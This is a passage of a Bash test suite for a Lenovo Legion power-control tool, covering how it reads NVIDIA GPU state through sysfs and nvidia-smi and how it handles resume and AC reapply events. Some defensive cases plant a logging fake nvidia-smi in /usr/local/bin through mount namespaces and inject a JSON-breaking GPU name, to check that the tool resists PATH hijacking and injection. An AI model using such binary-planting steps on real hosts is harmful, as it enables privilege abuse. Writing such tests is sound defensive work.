# `gpu`, one per argument after the message; each must be true.
assert_gpu() {
    local json="$1" message="$2"
    shift 2
    python3 -c '
import json, sys
document = sys.argv[1]
assert document.count("\n") == 0, "status --json is not one line"
gpu = json.loads(document)["gpu"]
for check in sys.argv[2:]:
    assert eval(check), f"{check} is false for {gpu!r}"
' "$json" "$@" || { printf 'FAIL: %s\n' "$message" >&2; exit 1; }
}

gpu_rows_of() {
    sed -n 's/^\(OK\|WARN\|FAIL\) *\(GPU[^ ]*\) .*/\2/p' <<<"$1" | tr '\n' ' ' | sed 's/ $//'
}

case_doctor_and_status_report_the_nvidia_gpu_read_only() {
    local report rc=0 json text
    report="$(run_cli doctor)" || rc=$?
    assert_eq '0' "$rc" "doctor failed in the default fake root: $report"
    assert_doctor_line OK GPU 'NVIDIA GeForce RTX 5080 Laptop GPU at 0000:01:00.0, driver 580.95.05' "$report" \
        'doctor did not identify the NVIDIA GPU and its driver'
    refute_contains 'woke it' "$report" 'doctor claimed it woke a GPU that was awake'
    assert_doctor_line OK GPU-services \
        'nvidia-powerd active (enabled), nvidia-persistenced inactive (enabled), persistence mode disabled' \
        "$report" 'doctor did not report the NVIDIA services and persistence mode'
    assert_doctor_line OK GPU-power-limit \
        'enforced 175 W, requested 175 W, default 80 W, range 5-175 W, drawing 140.5 W; changing it: untested, this check never writes' \
        "$report" 'doctor did not report the power limits'
    assert_doctor_line OK GPU-clocks \
        'graphics 2610 MHz now, 3090 MHz design max, supported 210-3090 MHz; clock lock: untested, this check never writes' \
        "$report" 'doctor did not report the clocks and the unsorted supported range'
    assert_doctor_line OK GPU-mode 'hybrid: the internal panel is driven by the AMD GPU at 0000:06:00.0' "$report" \
        'doctor did not infer the hybrid mode from the eDP panel'
    assert_doctor_line OK GPU-firmware \
        'lenovo-wmi-gamezone loaded; lenovo-wmi-other: 3 attributes, none for the GPU; read only' "$report" \
        'doctor did not report the Lenovo firmware attributes'
    assert_eq 'Limits CCD-map X3D-mode GPU GPU-services GPU-power-limit GPU-clocks GPU-mode GPU-outputs GPU-firmware GPU-limits Platform-profile BIOS Charger Fans Charge-mode systemd' \
        "$(sed -n 's/^\(OK\|WARN\|FAIL\) *\([^ ]*\) .*/\2/p' <<<"$report" | grep -A16 '^Limits$' | tr '\n' ' ' | sed 's/ $//')" \
        'the GPU rows are not one block between Limits and systemd'

    json="$(run_cli status --json)"
    assert_gpu "$json" 'status --json did not carry the default gpu value' \
        "gpu == json.loads('$GPU_DEFAULT') and list(gpu) == list(json.loads('$GPU_DEFAULT'))"
    assert_contains '"power_limit_w":175.00,"enforced_power_limit_w":175.0,' "$json" \
        'the watts were not printed as nvidia-smi printed them'
    assert_contains '"live_limits":{"state":"in_force","source":"live","checked_at":null,"detail":null},"gpu":{' \
        "$json" 'gpu is not right after live_limits'
    assert_contains '},"gpu_set":null,"profiles":[' "$json" 'gpu is not right before gpu_set and profiles'

    text="$(run_cli status)"
    assert_eq 'GPU:             NVIDIA GeForce RTX 5080 Laptop GPU, 175 W enforced (range 5-175 W), clocks up to 3090 MHz' \
        "$(grep -A1 '^RyzenAdj:' <<<"$text" | tail -n1)" 'the GPU line is not right after RyzenAdj'

    local -a LEGION_TEST_ENV=(LEGION_FAKE_NVIDIA_POWERD=not-found)
    assert_doctor_line WARN GPU-services \
        'nvidia-powerd not installed, nvidia-persistenced inactive (enabled), persistence mode disabled' \
        "$(run_cli doctor)" 'doctor did not report a unit systemd does not know as not installed'

    LEGION_TEST_ENV=(LEGION_FAKE_GPU_SUPPORTED_GR='900 3090 210 2550')
    assert_doctor_line OK GPU-clocks \
        'graphics 2610 MHz now, 3090 MHz design max, supported 210-3090 MHz; clock lock: untested, this check never writes' \
        "$(run_cli doctor)" 'doctor did not take the min and max of an unsorted supported clock list'
    LEGION_TEST_ENV=(LEGION_FAKE_GPU_SUPPORTED_EXIT=15)
    assert_doctor_line OK GPU-clocks \
        'graphics 2610 MHz now, 3090 MHz design max, supported range unknown; clock lock: untested, this check never writes' \
        "$(run_cli doctor)" 'doctor trusted the clock list of a failing supported-clocks query'

    LEGION_TEST_ENV=(LEGION_FAKE_GPU_DRIVER=590.10)
    assert_gpu "$(run_cli status --json)" 'driver_version did not come from the query of an active GPU' \
        'gpu["state"] == "active" and gpu["driver_version"] == "590.10"'
    LEGION_TEST_ENV=(LEGION_FAKE_GPU_DRIVER='[N/A]')
    assert_gpu "$(run_cli status --json)" 'an unreadable query driver did not fall back to the module version' \
        'gpu["state"] == "active" and gpu["driver_version"] == "580.95.05"'
}

case_status_never_wakes_a_suspended_dgpu_and_doctor_says_when_it_did() {
    local calls="$FAKE_ROOT_DIR/nvidia-calls" json text report
    printf 'suspended\n' > "$GPU_PCI/power/runtime_status"
    local -a LEGION_TEST_ENV=(LEGION_FAKE_NVIDIA_SMI_CALLS="$calls")
    json="$(run_cli status --json)"
    text="$(run_cli status)"
    [[ ! -e "$calls" ]] || {
        printf 'FAIL: status ran nvidia-smi on a suspended dGPU, which wakes it:\n%s\n' "$(<"$calls")" >&2
        exit 1
    }
    assert_gpu "$json" 'an asleep dGPU was not reported asleep with sysfs facts only' \
        'gpu["state"] == "asleep" and gpu["runtime_status"] == "suspended"' \
        'gpu["driver_version"] == "580.95.05" and gpu["mode"] == "hybrid" and gpu["detail"] is None' \
        'all(v is None for k, v in gpu.items() if k.endswith(("_w", "_mhz", "_control")))' \
        'gpu["name"] is None and gpu["persistence_mode"] is None'
    assert_contains 'GPU:             0000:01:00.0 asleep (runtime_status suspended); not woken to read it' "$text" \
        'status text did not say the dGPU was left asleep'

    report="$(run_cli doctor)"
    assert_doctor_line OK GPU 'driver 580.95.05; it was asleep (runtime_status suspended) and this check woke it' \
        "$report" 'doctor did not say it woke the dGPU'
    assert_eq '2' "$(grep -c '^nvidia-smi --query' "$calls" || true)" 'doctor did not run exactly the two queries'

    printf 'unsupported\n' > "$GPU_PCI/power/runtime_status"
    rm -f "$calls"
    assert_gpu "$(run_cli status --json)" 'a GPU without runtime PM was not read' 'gpu["state"] == "active"'
    rm -f "$GPU_PCI/power/runtime_status"
    assert_gpu "$(run_cli status --json)" 'a GPU with no runtime_status file was not read' \
        'gpu["state"] == "active" and gpu["runtime_status"] is None'
}

case_a_machine_without_an_nvidia_gpu_reports_none_and_never_runs_nvidia_smi() {
    local calls="$FAKE_ROOT_DIR/nvidia-calls" report rc=0
    rm -rf "$GPU_PCI" "$DRM/card0"
    local -a LEGION_TEST_ENV=(LEGION_FAKE_NVIDIA_SMI_CALLS="$calls")
    assert_contains '"gpu":null,"gpu_set":null,"profiles":[' "$(run_cli status --json)" 'no NVIDIA device did not give gpu null'
    assert_contains 'GPU:             no NVIDIA GPU found' "$(run_cli status)" 'status text did not say there is no GPU'
    report="$(run_cli doctor)" || rc=$?
    assert_eq '0' "$rc" "doctor failed on a machine without an NVIDIA GPU: $report"
    assert_eq 'GPU GPU-firmware GPU-limits' "$(gpu_rows_of "$report")" 'a machine without an NVIDIA GPU got more than its two GPU rows and GPU-limits'
    assert_doctor_line OK GPU 'no NVIDIA GPU on the PCI bus (a firmware setting that leaves only the integrated GPU also hides it)' \
        "$report" 'doctor did not explain a missing NVIDIA GPU'
    run_cli enable >/dev/null || assert_eq 'enabled' 'refused' 'enable refused an AMD-only machine'
    [[ ! -e "$calls" ]] || assert_eq 'never' 'invoked' 'nvidia-smi ran on a machine without an NVIDIA GPU'
}

case_a_missing_driver_or_nvidia_smi_is_a_named_state() {
    local calls="$FAKE_ROOT_DIR/nvidia-calls" report baseline
    baseline="$(run_cli doctor | sed -n 's/^Doctor result: 0 failure(s), \([0-9]*\) warning(s)\.$/\1/p')"
    [[ -n "$baseline" ]] || assert_eq 'a Doctor result line' 'none' 'the default doctor printed no result line'
    rm -rf "${MODULES:?}/nvidia"
    local -a LEGION_TEST_ENV=(LEGION_FAKE_NVIDIA_SMI_CALLS="$calls")
    assert_gpu "$(run_cli status --json)" 'an unloaded driver was not no_driver' \
        'gpu["state"] == "no_driver" and gpu["driver_version"] is None and gpu["power_limit_control"] is None'
    assert_contains 'GPU:             0000:01:00.0, nvidia driver not loaded' "$(run_cli status)" \
        'status text did not say the driver is not loaded'
    report="$(run_cli doctor)"
    assert_doctor_line OK GPU 'NVIDIA GPU at 0000:01:00.0; the nvidia driver is not loaded, so nothing more is read' \
        "$report" 'doctor did not report the unloaded driver'
    assert_eq 'GPU GPU-services GPU-mode GPU-outputs GPU-firmware GPU-limits' "$(gpu_rows_of "$report")" \
        'an unloaded driver printed rows that need nvidia-smi'
    [[ ! -e "$calls" ]] || assert_eq 'never' 'invoked' 'nvidia-smi ran without the nvidia driver'

    mkdir -p "$MODULES/nvidia"
    printf '580.95.05\n' > "$MODULES/nvidia/version"
    LEGION_TEST_ENV=(LEGION_POWERCTL_NVIDIA_SMI_BIN="$FAKE_ROOT_DIR/absent/nvidia-smi")
    assert_gpu "$(run_cli status --json)" 'a missing nvidia-smi was not no_nvidia_smi' \
        'gpu["state"] == "no_nvidia_smi" and gpu["driver_version"] == "580.95.05"'
    assert_contains 'GPU:             0000:01:00.0, nvidia-smi not found' "$(run_cli status)" \
        'status text did not say nvidia-smi is missing'
    report="$(run_cli doctor)"
    assert_doctor_line WARN GPU 'with driver 580.95.05, but no root-owned nvidia-smi in /usr/bin or /usr/local/bin; install nvidia-utils' \
        "$report" 'doctor did not warn about the missing nvidia-smi'
    assert_contains "Doctor result: 0 failure(s), $(( baseline + 1 )) warning(s)." "$report" \
        'the missing nvidia-smi did not add one warning to the doctor result'
}

case_a_failing_or_hanging_nvidia_smi_is_unreadable_never_a_failure() {
    local json text report rc=0 start elapsed baseline long
    baseline="$(run_cli doctor | sed -n 's/^Doctor result: 0 failure(s), \([0-9]*\) warning(s)\.$/\1/p')"
    [[ -n "$baseline" ]] || assert_eq 'a Doctor result line' 'none' 'the default doctor printed no result line'
    local -a LEGION_TEST_ENV=(LEGION_FAKE_NO_NVIDIA=1)
    json="$(run_cli status --json)" || rc=$?
    assert_eq '0' "$rc" 'a failing nvidia-smi changed the status exit code'
    assert_gpu "$json" 'a failing nvidia-smi was not unreadable with its message' \
        'gpu["state"] == "unreadable" and gpu["detail"].startswith("NVIDIA-SMI has failed")' \
        'len(gpu["detail"].encode()) <= 200 and gpu["power_limit_control"] is None'
    text="$(run_cli status)" || rc=$?
    assert_eq '0' "$rc" 'a failing nvidia-smi failed the status text'
    assert_contains 'GPU:             0000:01:00.0, unreadable: NVIDIA-SMI has failed' "$text" \
        'status text did not say why the GPU is unreadable'
    report="$(run_cli doctor)" || rc=$?
    assert_eq '0' "$rc" 'a failing nvidia-smi failed doctor'
    assert_doctor_line WARN GPU 'NVIDIA GPU at 0000:01:00.0: nvidia-smi failed: NVIDIA-SMI has failed' "$report" \
        'doctor did not warn with the nvidia-smi message'
    assert_eq 'GPU GPU-services GPU-mode GPU-outputs GPU-firmware GPU-limits' "$(gpu_rows_of "$report")" \
        'an unreadable GPU printed limit or clock rows'
    assert_contains "Doctor result: 0 failure(s), $(( baseline + 1 )) warning(s)." "$report" \
        'the GPU WARN row did not add one warning to the doctor result'

    long="$(printf 'x%.0s' {1..600})"
    LEGION_TEST_ENV=(LEGION_FAKE_NO_NVIDIA=1 LEGION_FAKE_NVIDIA_SMI_ERROR=$'NVIDIA-SMI\001 has failed: '"$long")
    assert_gpu "$(run_cli status --json)" 'a long nvidia-smi message was not cut to 200 bytes without control characters' \
        'gpu["detail"] == ("NVIDIA-SMI has failed: " + "x" * 600)[:200]'
    LEGION_TEST_ENV=(LEGION_FAKE_NO_NVIDIA=1 LEGION_FAKE_NVIDIA_SMI_ERROR=$'\n \t\nUnable to determine the device handle  ')
    assert_gpu "$(run_cli status --json)" 'the detail was not the first non-blank output line, trimmed' \
        'gpu["detail"] == "Unable to determine the device handle"'

    LEGION_TEST_ENV=(LEGION_FAKE_GPU_BUS_ID=00000000:03:00.0)
    assert_gpu "$(run_cli status --json)" 'a device nvidia-smi does not list was not unreadable' \
        'gpu["state"] == "unreadable" and gpu["detail"] == "nvidia-smi does not list 0000:01:00.0"'

    if ! command -v timeout >/dev/null 2>&1; then
        skip_without_namespaces 'timeout from coreutils is not installed'
        return 0
    fi
    LEGION_TEST_ENV=(LEGION_FAKE_NVIDIA_SMI_SLEEP=8)
    start="$(date +%s%N)"
    json="$(run_cli status --json)" || rc=$?
    elapsed=$(( ($(date +%s%N) - start) / 1000000 ))
    assert_eq '0' "$rc" 'a hanging nvidia-smi changed the status exit code'
    (( elapsed < 8000 )) || assert_eq 'under 8000 ms' "$elapsed ms" 'status waited for a hanging nvidia-smi'
    assert_gpu "$json" 'a hanging nvidia-smi was not unreadable' \
        'gpu["state"] == "unreadable" and gpu["detail"] == "nvidia-smi did not answer within 5 s"'
}

case_unsupported_and_bogus_cells_are_null_never_zero() {
    local json report
    local -a LEGION_TEST_ENV=(LEGION_FAKE_GPU_MIN_W='[N/A]' LEGION_FAKE_GPU_POWER_MANAGEMENT='[Not Supported]'
        LEGION_FAKE_GPU_W=749.67 LEGION_FAKE_GPU_MAX_CLOCK_MHZ='[N/A]' LEGION_FAKE_GPU_SUPPORTED_GR='[N/A]')
    json="$(run_cli status --json)"
    assert_gpu "$json" 'an unsupported or bogus cell was not null' \
        'gpu["state"] == "active" and gpu["min_power_limit_w"] is None and gpu["power_draw_w"] is None' \
        'gpu["max_graphics_clock_mhz"] is None and gpu["max_power_limit_w"] == 175.0' \
        'gpu["power_limit_control"] == "not_supported" and gpu["clock_lock_control"] == "not_supported"'
    refute_contains ':0,' "$json" 'a cell was coerced to 0'
    report="$(run_cli doctor)"
    assert_doctor_line OK GPU-power-limit 'range unknown-175 W, drawing unknown W; changing it: not supported by the driver' \
        "$report" 'doctor did not show the unreadable cells as unknown'
    assert_doctor_line OK GPU-clocks 'graphics 2610 MHz now, unknown MHz design max, supported range unknown; clock lock: not supported by the driver' \
        "$report" 'doctor did not show an unsupported clock table as unknown'

    LEGION_TEST_ENV=(LEGION_FAKE_GPU_POWER_MANAGEMENT='[Not Supported]')
    assert_gpu "$(run_cli status --json)" 'power management not Supported still allowed a power limit' \
        'gpu["power_limit_control"] == "not_supported" and gpu["clock_lock_control"] == "untested"'
    LEGION_TEST_ENV=(LEGION_FAKE_GPU_MIN_W=80.00 LEGION_FAKE_GPU_MAX_W=80.00)
    assert_gpu "$(run_cli status --json)" 'an empty power range still allowed a power limit' \
        'gpu["power_limit_control"] == "not_supported"'
    LEGION_TEST_ENV=(LEGION_FAKE_GPU_LIMIT_W=0.00 LEGION_FAKE_GPU_W=0.00 LEGION_FAKE_GPU_DEFAULT_W=400.001
        LEGION_FAKE_GPU_CLOCK_MHZ=0 LEGION_FAKE_GPU_REQUESTED_W=0175.0)
    assert_gpu "$(run_cli status --json)" 'an out-of-range cell was accepted' \
        'gpu["enforced_power_limit_w"] is None and gpu["power_draw_w"] == 0' \
        'gpu["default_power_limit_w"] is None and gpu["graphics_clock_mhz"] is None and gpu["power_limit_w"] is None'
    LEGION_TEST_ENV=(LEGION_FAKE_GPU_CLOCK_MHZ=10000 LEGION_FAKE_GPU_MAX_CLOCK_MHZ=10001)
    assert_gpu "$(run_cli status --json)" 'the 10000 MHz bound is not where the contract puts it' \
        'gpu["graphics_clock_mhz"] == 10000 and gpu["max_graphics_clock_mhz"] is None'
}

case_the_probe_picks_the_display_device_row_and_infers_the_mode() {
    local -a LEGION_TEST_ENV=(LEGION_FAKE_GPU_SECOND_BUS_ID=00000000:02:00.0)
    assert_gpu "$(run_cli status --json)" 'a second GPU row displaced the device on the PCI bus' \
        'gpu["state"] == "active" and gpu["pci_bus_id"] == "0000:01:00.0"' \
        'gpu["name"] == "NVIDIA GeForce RTX 5080 Laptop GPU"'

    # stderr is merged into the rows, and a warning ending in the bus id is not a row.
    cat > "$FAKE_ROOT_DIR/warning-nvidia-smi" <<EOF_FAKE
#!/usr/bin/env bash
printf 'WARNING: infoROM is corrupted at gpu 0000:01:00.0\n'
exec $(printf '%q' "$FAKEBIN/nvidia-smi") "\$@"
EOF_FAKE
    chmod +x "$FAKE_ROOT_DIR/warning-nvidia-smi"
    LEGION_TEST_ENV=(LEGION_POWERCTL_NVIDIA_SMI_BIN="$FAKE_ROOT_DIR/warning-nvidia-smi")
    assert_gpu "$(run_cli status --json)" 'an nvidia-smi warning line that ends in the bus id was taken for the GPU row' \
        'gpu["state"] == "active" and gpu["name"] == "NVIDIA GeForce RTX 5080 Laptop GPU"' \
        'gpu["enforced_power_limit_w"] == 175.0'
    assert_doctor_line OK GPU 'NVIDIA GeForce RTX 5080 Laptop GPU at 0000:01:00.0, driver 580.95.05' \
        "$(run_cli doctor)" 'doctor took an nvidia-smi warning line for the GPU row'
    LEGION_TEST_ENV=()

    mv "$DRM/card1-eDP-1" "$DRM/card0-eDP-1"
    assert_gpu "$(run_cli status --json)" 'an eDP panel on the NVIDIA card was not discrete' 'gpu["mode"] == "discrete"'
    assert_doctor_line OK GPU-mode 'discrete (dGPU only): the internal panel is driven by the NVIDIA GPU' \
        "$(run_cli doctor)" 'doctor did not report the discrete mode'
    printf 'disconnected\n' > "$DRM/card0-eDP-1/status"
    assert_gpu "$(run_cli status --json)" 'no connected eDP panel was not unknown' 'gpu["mode"] == "unknown"'
    assert_doctor_line OK GPU-mode 'unknown: no connected internal panel (eDP) found' \
        "$(run_cli doctor)" 'doctor did not report the unknown mode'

    # A non-display NVIDIA function that sorts before the GPU is not the GPU.
    mkdir -p "$PCI_DEVICES/0000:00:08.0"
    printf '0x10de\n' > "$PCI_DEVICES/0000:00:08.0/vendor"
    printf '0x0c0330\n' > "$PCI_DEVICES/0000:00:08.0/class"
    assert_gpu "$(run_cli status --json)" 'a non-display NVIDIA function was taken for the GPU' \
        'gpu["state"] == "active" and gpu["pci_bus_id"] == "0000:01:00.0"'

    mv "$GPU_PCI" "$PCI_DEVICES/0000:c1:00.0"
    ln -sfn ../../../bus/pci/devices/0000:c1:00.0 "$DRM/card0/device"
    LEGION_TEST_ENV=(LEGION_FAKE_GPU_BUS_ID=00000000:C1:00.0)
    assert_gpu "$(run_cli status --json)" 'an upper-case bus id from nvidia-smi did not match the sysfs device' \
        'gpu["state"] == "active" and gpu["pci_bus_id"] == "0000:c1:00.0"'
}

case_doctor_lists_lenovo_gpu_attribute_names_only() {
    mkdir -p "$FW_ATTRS/lenovo-wmi-other/attributes/gpu_nv_ctgp" "$FW_ATTRS/lenovo-wmi-other/attributes/dgpu_enable"
    printf '15\n' > "$FW_ATTRS/lenovo-wmi-other/attributes/gpu_nv_ctgp/current_value"
    local report
    report="$(run_cli doctor)"
    assert_doctor_line OK GPU-firmware \
        'lenovo-wmi-gamezone loaded; lenovo-wmi-other: 5 attributes, GPU ones: dgpu_enable gpu_nv_ctgp; read only' \
        "$report" 'doctor did not list the GPU firmware attribute names'
    refute_contains '15' "$(grep -E '^OK +GPU-firmware ' <<<"$report")" 'doctor printed a firmware attribute value'

    rm -rf "${MODULES:?}/lenovo_wmi_gamezone" "${FW_ATTRS:?}/lenovo-wmi-other"
    assert_doctor_line OK GPU-firmware 'lenovo-wmi-gamezone not loaded; no lenovo-wmi-other firmware attributes; read only' \
        "$(run_cli doctor)" 'doctor did not report missing Lenovo firmware interfaces'
}

case_a_hostile_gpu_name_stays_one_line_of_json() {
    local json
    local -a LEGION_TEST_ENV=(LEGION_FAKE_GPU_NAME=$'Evil "GPU", \\ x\ty')
    json="$(run_cli status --json)"
    assert_gpu "$json" 'a hostile GPU name broke the JSON or shifted the columns' \
        'gpu["name"] == "Evil \"GPU\", \\ xy"' \
        'gpu["enforced_power_limit_w"] == 175.0 and gpu["max_graphics_clock_mhz"] == 3090 and gpu["state"] == "active"'
    assert_contains 'GPU:             Evil "GPU", \ xy, 175 W enforced' "$(run_cli status)" \
        'status text did not print the cleaned name'
    LEGION_TEST_ENV=(LEGION_FAKE_GPU_NAME='[N/A]')
    assert_gpu "$(run_cli status --json)" 'a [N/A] name was not null' 'gpu["state"] == "active" and gpu["name"] is None'
    LEGION_TEST_ENV=(LEGION_FAKE_GPU_NAME='NVIDIA Test GPU   ')
    assert_gpu "$(run_cli status --json)" 'trailing whitespace was kept in the name' 'gpu["name"] == "NVIDIA Test GPU"'
}

case_status_and_doctor_never_write_to_the_gpu() {
    local counted="$FAKE_ROOT_DIR/counted" calls="$FAKE_ROOT_DIR/nvidia-calls"
    : > "$LOG"
    run_cli doctor >/dev/null
    run_cli status >/dev/null
    run_cli status --json >/dev/null
    run_cli enable --force >/dev/null
    run_cli apply quiet >/dev/null
    assert_eq '0' "$(grep -c '^nvidia-smi' "$LOG" || true)" 'a command ran nvidia-smi with something other than a query'

    if (( EUID == 0 )); then
        printf '  (skipped the TESTING=0 half: running as root)\n'
        return 0
    fi
    cat > "$FAKE_ROOT_DIR/counting-nvidia-smi" <<EOF_FAKE
#!/usr/bin/env bash
printf 'called\n' >> $(printf '%q' "$counted")
exec $(printf '%q' "$FAKEBIN/nvidia-smi") "\$@"
EOF_FAKE
    chmod +x "$FAKE_ROOT_DIR/counting-nvidia-smi"
    env "${FAKE_ENV[@]}" LEGION_POWERCTL_TESTING=0 \
        LEGION_POWERCTL_NVIDIA_SMI_BIN="$FAKE_ROOT_DIR/counting-nvidia-smi" \
        "$FAKE_CLI" status --json >/dev/null
    [[ ! -e "$counted" ]] || assert_eq 'never' 'ran' 'without TESTING the nvidia-smi override was run'
    env "${FAKE_ENV[@]}" LEGION_POWERCTL_TESTING=0 LEGION_FAKE_NVIDIA_SMI_CALLS="$calls" \
        PATH="$FAKEBIN:$PATH" "$FAKE_CLI" doctor >/dev/null 2>&1 || true
    [[ ! -e "$calls" ]] || assert_eq 'never' 'ran' 'without TESTING an nvidia-smi on PATH was run'
    env "${FAKE_ENV[@]}" LEGION_POWERCTL_NVIDIA_SMI_BIN="$FAKE_ROOT_DIR/counting-nvidia-smi" \
        "$FAKE_CLI" status --json >/dev/null
    assert_file_contains 'called' "$counted" 'TESTING no longer reaches the counting nvidia-smi'

    # TESTING skips the ownership check, so only the directory list keeps PATH out here.
    if [[ -e /usr/bin/nvidia-smi || -e /usr/local/bin/nvidia-smi ]]; then
        printf '  (skipped the PATH lookup half: this host has an nvidia-smi in /usr/bin or /usr/local/bin)\n'
        return 0
    fi
    rm -f "$calls"
    env "${FAKE_ENV[@]}" LEGION_POWERCTL_NVIDIA_SMI_BIN= LEGION_FAKE_NVIDIA_SMI_CALLS="$calls" \
        PATH="$FAKEBIN:$PATH" "$FAKE_CLI" doctor >/dev/null 2>&1 || true
    assert_gpu "$(env "${FAKE_ENV[@]}" LEGION_POWERCTL_NVIDIA_SMI_BIN= LEGION_FAKE_NVIDIA_SMI_CALLS="$calls" \
        PATH="$FAKEBIN:$PATH" "$FAKE_CLI" status --json)" 'the nvidia-smi lookup searched PATH' \
        'gpu["state"] == "no_nvidia_smi"'
    [[ ! -e "$calls" ]] || assert_eq 'never' 'ran' 'the nvidia-smi lookup ran one found on PATH'
}

# Root drops PCI_ROOT and MODULES_ROOT, so a mount namespace lays the fake GPU and its
# driver over /sys; otherwise the probe stops before the nvidia-smi lookup on any host
# without an NVIDIA GPU, and the case would check nothing. A planted nvidia-smi over
# /usr/local/bin is a candidate the lookup must meet and refuse: in the namespace the
# real root owns nothing, so no path to it is root-controlled.
case_root_never_runs_an_nvidia_smi_override_or_one_on_path() {
    local calls="$FAKE_ROOT_DIR/nvidia-calls" planted="$FAKE_ROOT_DIR/planted-nvidia" command json
    local marker="$FAKE_ROOT_DIR/planted-nvidia.log"
    # shellcheck disable=SC2016
    local overlay='mount --bind "$1" /sys/bus/pci/devices && mount --bind "$2" /sys/module &&
        mount --bind "$3" /usr/local/bin && shift 3 && exec "$@"'
    mkdir -p "$planted"
    # shellcheck disable=SC2016
    printf '#!/bin/sh\nprintf "%%s\\n" "$*" >> %q\nexit 0\n' "$marker" > "$planted/nvidia-smi"
    chmod 0755 "$planted" "$planted/nvidia-smi"
    if ! unshare -rm bash -c "$overlay" _ "$PCI_DEVICES" "$MODULES" "$planted" true >/dev/null 2>&1; then
        skip_without_namespaces 'unprivileged user and mount namespaces cannot lay the fake GPU over /sys'
        return 0
    fi
    as_root_over_fake_gpu() {
        unshare -rm bash -c "$overlay" _ "$PCI_DEVICES" "$MODULES" "$planted" env "${FAKE_ENV[@]}" \
            LEGION_FAKE_NVIDIA_SMI_CALLS="$calls" PATH="$FAKEBIN:$PATH" "$FAKE_CLI" "$@"
    }
    json="$(as_root_over_fake_gpu status --json 2>/dev/null || true)"
    assert_gpu "$json" 'as root the probe did not refuse every nvidia-smi it met' \
        'gpu is not None and gpu["pci_bus_id"] == "0000:01:00.0" and gpu["state"] == "no_nvidia_smi"'
    for command in doctor status; do
        as_root_over_fake_gpu "$command" >/dev/null 2>&1 || true
    done
    [[ ! -e "$calls" ]] || {
        printf 'FAIL: root ran the fake nvidia-smi:\n%s\n' "$(<"$calls")" >&2
        exit 1
    }
    [[ ! -e "$marker" ]] || {
        printf 'FAIL: root ran an nvidia-smi in /usr/local/bin that root does not control:\n%s\n' "$(<"$marker")" >&2
        exit 1
    }
}

run_case case_doctor_and_status_report_the_nvidia_gpu_read_only \
    'doctor and status report the NVIDIA GPU read only, in a block after Limits'
run_case case_status_never_wakes_a_suspended_dgpu_and_doctor_says_when_it_did \
    'status never wakes a suspended dGPU, and doctor says when it woke one'
run_case case_a_machine_without_an_nvidia_gpu_reports_none_and_never_runs_nvidia_smi \
    'a machine without an NVIDIA GPU reports none and never runs nvidia-smi'
run_case case_a_missing_driver_or_nvidia_smi_is_a_named_state \
    'a missing nvidia driver or nvidia-smi is a named state, not an error'
run_case case_a_failing_or_hanging_nvidia_smi_is_unreadable_never_a_failure \
    'a failing, unlisted or hanging nvidia-smi is unreadable with the reason, never a failure'
run_case case_unsupported_and_bogus_cells_are_null_never_zero \
    'unsupported, bogus and out-of-range nvidia-smi cells are null, never 0'
run_case case_the_probe_picks_the_display_device_row_and_infers_the_mode \
    'the probe reads the row of the PCI display device and infers the mode from the eDP panel'
run_case case_doctor_lists_lenovo_gpu_attribute_names_only \
    'doctor lists Lenovo GPU firmware attribute names, never their values'
run_case case_a_hostile_gpu_name_stays_one_line_of_json \
    'a GPU name with a comma, quote, backslash or tab stays one line of valid JSON'
run_case case_status_and_doctor_never_write_to_the_gpu \
    'no command runs nvidia-smi beyond its two queries, TESTING=0 ignores the override, and PATH is never searched'
run_case case_root_never_runs_an_nvidia_smi_override_or_one_on_path \
    'root never runs an nvidia-smi override, nor one it does not control on PATH or in /usr/local/bin'

set_reapply_on() {
    printf 'ACTIVE_PROFILE=%s\nREAPPLY_ON=%s\n' "${2:-balanced-plus}" "$1" > "$ETC/config.conf"
}

assert_event_changed_nothing() {
    local record_before="$1" message="$2"
    assert_eq '' "$(<"$LOG")" "$message: a helper ran"
    assert_eq "$record_before" "$(<"$STATE/last-apply.env")" "$message: the apply record changed"
}

case_apply_event_refuses_a_bad_argv_and_changes_nothing() {
    local before out rc argv
    local -a argvs=(
        '--event|--event needs a value: resume or ac.'
        '--event --dry-run|--event needs a value: resume or ac.'
        "--event lid|Unknown event 'lid'; use resume or ac."
        'quiet --event resume|apply --event applies the boot profile and takes no PROFILE.'
        '--event ac quiet|apply --event applies the boot profile and takes no PROFILE.'
        '--boot --event resume|Use either --boot or --event, not both.'
        '--event resume --boot|Use either --boot or --event, not both.'
    )
    set_reapply_on resume,ac
    before="$(<"$STATE/last-apply.env")"
    for argv in "${argvs[@]}"; do
        local -a words
        read -r -a words <<<"${argv%%|*}"
        : > "$LOG"
        rc=0
        out="$(run_cli apply "${words[@]}" 2>&1)" || rc=$?
        assert_eq '1' "$rc" "apply ${argv%%|*} was not refused"
        assert_contains "${argv#*|}" "$out" "apply ${argv%%|*} was refused with the wrong reason"
        assert_event_changed_nothing "$before" "apply ${argv%%|*}"
    done
}

case_apply_event_does_nothing_unless_reapply_on_names_it() {
    local before out rc lock_fd value
    before="$(<"$STATE/last-apply.env")"
    hold_power_lock_file
    exec {lock_fd}>> "$STATE/power-v2.lock"
    flock -n "$lock_fd"
    for value in '' none ac; do
        if [[ -n "$value" ]]; then set_reapply_on "$value"; else printf 'ACTIVE_PROFILE=quiet\n' > "$ETC/config.conf"; fi
        : > "$LOG"
        rc=0
        out="$(exec {lock_fd}>&-; LEGION_POWERCTL_EVENT_LOCK_WAIT_S=0 run_cli apply --event resume 2>&1)" || rc=$?
        assert_eq '0' "$rc" "an event REAPPLY_ON='$value' does not name failed, or waited for the lock"
        assert_eq "Reapply after resume is off: REAPPLY_ON in $ETC/config.conf does not name it. Nothing was applied." \
            "$out" "REAPPLY_ON='$value' did not say the resume reapply is off"
        assert_event_changed_nothing "$before" "REAPPLY_ON='$value'"
    done
    flock -u "$lock_fd"
    exec {lock_fd}>&-
}

case_apply_event_skips_while_the_boot_service_is_not_enabled() {
    local before out rc state
    set_reapply_on resume,ac
    before="$(<"$STATE/last-apply.env")"
    for state in disabled masked masked-runtime; do
        local -a LEGION_TEST_ENV=(LEGION_FAKE_SERVICE_ENABLED="$state")
        : > "$LOG"
        rc=0
        out="$(run_cli apply --event ac 2>&1)" || rc=$?
        assert_eq '0' "$rc" "an event with the boot service $state failed"
        assert_eq "Reapply after ac skipped: legion-powerctl.service is $state, not enabled. Nothing was applied." \
            "$out" "an event with the boot service $state did not say why it skipped"
        assert_event_changed_nothing "$before" "the boot service $state"
    done
    local -a LEGION_TEST_ENV=(LEGION_POWERCTL_SYSTEMCTL_BIN="$FAKEBIN/no-such-systemctl")
    : > "$LOG"
    out="$(run_cli apply --event resume 2>&1)"
    assert_eq "Reapply after resume skipped: legion-powerctl.service is unknown, not enabled. Nothing was applied." \
